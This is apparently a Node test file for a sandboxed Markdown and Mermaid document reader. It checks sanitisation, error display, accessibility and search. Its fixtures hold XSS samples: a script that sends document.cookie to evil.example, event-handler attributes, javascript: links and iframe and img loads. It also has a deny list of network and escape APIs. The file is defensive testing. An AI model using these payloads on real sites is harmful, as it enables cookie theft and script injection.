// Cases for the Documents view's reader (ui/docs-reader.js), which draws Markdown documents
// and their Mermaid diagrams inside the documents sandbox. tests/ui.rs runs this with node.
// The reader runs on the fake page with a stub renderer in place of Mermaid, in a context
// that has nothing but the page: no network, no other window.
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");
const { document, Element } = require("./fake-page.cjs");

const source = (file) => fs.readFileSync(path.join(__dirname, "..", "ui", file), "utf8");
const reader = source("docs-reader.js");
const context = vm.createContext({ document, console });
vm.runInContext(source("markdown.js"), context);
vm.runInContext(reader, context);
const docsReader = vm.runInContext("docsReader", context);

const all = (node) => [node, ...node.children.flatMap(all)];
const named = (node, tag) => all(node).filter((n) => n.localName === tag);

// A renderer standing in for Mermaid: a block holding BROKEN doesn't parse; the others draw as
// an SVG that holds what a hostile diagram could: script, handlers, links out, a frame.
function stubRenderer() {
  const calls = [];
  return {
    calls,
    async render(code, theme) {
      calls.push({ code, theme });
      if (code.includes("BROKEN")) throw new Error("Parse error on line 2: expecting an arrow");
      const svg = new Element("svg");
      svg.setAttribute("viewBox", "0 0 100 50");
      svg.setAttribute("onload", "steal()");
      const script = new Element("script");
      script.textContent = "fetch('https://evil.example/?' + document.cookie)";
      const out = new Element("a");
      out.setAttribute("href", "https://evil.example/");
      out.setAttribute("xlink:href", "javascript:steal()");
      out.setAttribute("onclick", "steal()");
      out.append(new Element("text"));
      const inside = new Element("a");
      inside.setAttribute("href", "#node-1");
      const object = new Element("foreignObject");
      const frame = new Element("iframe");
      frame.setAttribute("src", "https://evil.example/");
      const img = new Element("img");
      img.setAttribute("src", "https://evil.example/pixel");
      img.setAttribute("onerror", "steal()");
      object.append(frame, img);
      const animate = new Element("animate");
      animate.setAttribute("attributeName", "href");
      animate.setAttribute("to", "javascript:steal()");
      svg.append(script, out, inside, object, animate);
      return svg;
    },
  };
}

const text = [
  "# Design of <b>the list</b>",
  "",
  "Markup stays text: <script>steal()</script> <img src=x onerror=steal()> and [a link](https://evil.example/).",
  "",
  "## Use cases",
  "",
  "```mermaid",
  "---",
  "title: Who does what",
  "---",
  "flowchart LR",
  "  M[Member]:::actor --> uc1([Add an item])",
  "  accDescr: The member adds items",
  "```",
  "",
  "## Broken",
  "",
  "```mermaid",
  "sequenceDiagram",
  "  BROKEN <script>steal()</script>",
  "```",
  "",
  "```js",
  "fetch('/api/state')",
  "```",
].join("\n");

(async () => {
  // Each Mermaid block becomes a diagram figure; a broken block shows its error and source.
  const renderer = stubRenderer();
  const shown = docsReader.renderDocument(text, { renderer, theme: "dark" });
  await shown.drawn;
  const figures = shown.root.querySelectorAll("figure.diagram");
  assert.strictEqual(figures.length, 2);
  assert.deepStrictEqual(renderer.calls.map((c) => c.theme), ["dark", "dark"]);
  assert.ok(renderer.calls[0].code.startsWith("---\ntitle: Who does what"));

  const [good, broken] = shown.diagrams;
  assert.strictEqual(good.figure.querySelector("figcaption").textContent, "Who does what");
  assert.strictEqual(good.info.name, "use case diagram");
  assert.strictEqual(good.canvas.getAttribute("role"), "img");
  assert.strictEqual(good.canvas.getAttribute("aria-labelledby"), good.figure.querySelector("figcaption").id);
  const described = good.canvas.getAttribute("aria-describedby").split(" ").map((id) => good.figure.querySelector(`#${id}`));
  assert.ok(described.every(Boolean), "the canvas's descriptions are in its figure");
  assert.match(described[0].textContent, /^Use case diagram: The member adds items\./);
  assert.strictEqual(described[1].textContent, renderer.calls[0].code, "screen readers get the source");
  assert.strictEqual(good.canvas.children[0].localName, "svg");
  assert.ok(good.error.hidden);
  for (const b of Object.values(good.buttons)) assert.ok(!b.disabled, b.textContent);
  assert.deepStrictEqual(Object.values(good.buttons).map((b) => b.textContent),
    ["Open large", "Copy SVG", "Copy Mermaid source"]);

  assert.ok(broken.figure.className.split(" ").includes("diagram-broken"));
  assert.ok(!broken.error.hidden);
  assert.strictEqual(broken.error.textContent, "This diagram doesn't parse: Parse error on line 2: expecting an arrow");
  assert.ok(broken.canvas.hidden);
  assert.ok(broken.details.open, "its source shows under the error");
  assert.ok(broken.details.textContent.includes("BROKEN <script>steal()</script>"));
  assert.ok(broken.buttons.large.disabled && broken.buttons.copySvg.disabled);
  assert.ok(!broken.buttons.copySource.disabled);

  // Other fenced blocks stay code.
  assert.ok(named(shown.root, "code").some((c) => c.textContent === "fetch('/api/state')"));

  // Script in a document or a diagram can't run or reach out: markup stays text, a link is its
  // address in text, and the diagram's SVG keeps nothing that runs, loads or links out.
  const svg = good.canvas.children[0];
  for (const tag of ["script", "iframe", "img", "animate", "b"]) {
    assert.deepStrictEqual(named(shown.root, tag), [], tag);
  }
  assert.ok(shown.root.textContent.includes("<script>steal()</script> <img src=x onerror=steal()>"));
  assert.ok(shown.root.textContent.includes("a link <https://evil.example/>"));
  for (const node of all(svg)) {
    for (const name of node.getAttributeNames()) assert.ok(!name.startsWith("on"), `${node.localName} ${name}`);
  }
  const links = named(shown.root, "a");
  assert.deepStrictEqual(links.map((a) => a.getAttribute("href")), [null, "#node-1"]);
  assert.strictEqual(links[0].getAttribute("xlink:href"), null);
  assert.strictEqual(shown.outline[0].node.textContent, "Design of <b>the list</b>");

  // Without Mermaid in the build, each diagram says so and shows its source.
  const plain = docsReader.renderDocument(text, { renderer: null });
  await plain.drawn;
  assert.ok(plain.diagrams.every((d) => d.figure.className.includes("diagram-unavailable") && d.details.open));
  assert.strictEqual(plain.diagrams[0].canvas.textContent, docsReader.NO_MERMAID);

  // Mermaid runs with securityLevel strict, without HTML labels; its errors reach the figure.
  assert.strictEqual(docsReader.mermaidRenderer(undefined), null);
  const configs = [];
  const mermaid = {
    initialize: (config) => configs.push(config),
    render: async () => { throw new Error("Lexical error on line 1"); },
  };
  const real = docsReader.mermaidRenderer(mermaid);
  await assert.rejects(real.render("flowchart LR\n  A -->", "light"), /Lexical error on line 1/);
  assert.strictEqual(configs[0].securityLevel, "strict");
  assert.strictEqual(configs[0].startOnLoad, false);
  assert.strictEqual(configs[0].htmlLabels, false);
  assert.strictEqual(configs[0].theme, "default");
  assert.strictEqual(real.config("dark").theme, "dark");

  // Mermaid writes its SVG as HTML: C4's person icon has an xlink:href whose prefix the svg
  // element doesn't declare. XML refuses that, as it refuses a prefix declared twice (as this
  // parser does), so the reader declares xlink when the SVG doesn't.
  context.DOMParser = class {
    parseFromString(text) {
      const root = /^<svg\b[^>]*>/.exec(text)?.[0] ?? "";
      const declared = root.match(/\sxmlns:xlink=/g)?.length ?? 0;
      const refused = declared > 1 || (declared === 0 && /\sxlink:href=/.test(text));
      const svg = new Element("svg");
      return { documentElement: svg, getElementsByTagName: (tag) => (tag === "parsererror" && refused ? [svg] : []) };
    }
  };
  document.importNode ??= (node) => node;
  for (const svg of [
    '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="data:image/png;base64,AA=="></image></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="#a"></use></svg>',
  ]) {
    const c4 = docsReader.mermaidRenderer({ initialize() {}, render: async () => ({ svg }) });
    assert.strictEqual((await c4.render("C4Context", "light")).localName, "svg", svg);
  }
  assert.strictEqual(docsReader.themeFromHash("#theme=dark"), "dark");
  assert.strictEqual(docsReader.themeFromHash("#x"), null);

  // The reader: a tree of the documents, the README first, search and a table of contents.
  const root = new Element("div");
  document.body.append(root);
  const view = docsReader.start(root, {
    title: "Wishlist",
    source: "shared folder app",
    documents: [
      { path: "README.md", text: "# Wishlist\n\nSee the design." },
      { path: "design/architecture.md", text: "# Architecture\n\n## Context\n\nThe member's browser.\n\n## Components\n\nText." },
      { path: "spec/SPEC.md", text: "# Spec\n\nUS-1: a member adds an item." },
    ],
  }, { renderer: stubRenderer() });
  const tree = root.querySelectorAll(".doc-link").map((b) => b.getAttribute("data-path"));
  assert.deepStrictEqual(tree.sort(), ["README.md", "design/architecture.md", "spec/SPEC.md"]);
  assert.strictEqual(root.querySelector('[aria-current="page"]').getAttribute("data-path"), "README.md");
  assert.deepStrictEqual(Array.from(view.search("MEMBER"), (r) => r.doc.path), ["design/architecture.md", "spec/SPEC.md"]);
  view.open(view.search("components")[0].doc);
  assert.deepStrictEqual(root.querySelectorAll(".toc-link").map((b) => b.textContent),
    ["Architecture", "Context", "Components"]);
  assert.strictEqual(root.querySelector('[aria-current="page"]').getAttribute("data-path"), "design/architecture.md");

  // The reader's code has no way out of its frame: no requests, no messages, no other window,
  // no HTML from strings, no code from strings.
  const code = reader.replace(/^\s*\/\/.*$/gm, "");
  for (const banned of [/\bfetch\b/, /XMLHttpRequest/, /WebSocket/, /EventSource/, /sendBeacon/,
    /postMessage/, /importScripts/, /\bWorker\b/, /\b(?:parent|top|opener|frameElement)\b/,
    /window\.open/, /location\.(?:assign|replace|href)/, /innerHTML|outerHTML|insertAdjacentHTML/,
    /document\.write/, /\beval\(/, /new Function/, /setTimeout\(\s*["'`]/]) {
    assert.ok(!banned.test(code), `docs-reader.js uses ${banned}`);
  }
  console.log("ok: docs reader");
})().catch((err) => {
  console.error(err);
  process.exit(1);
});
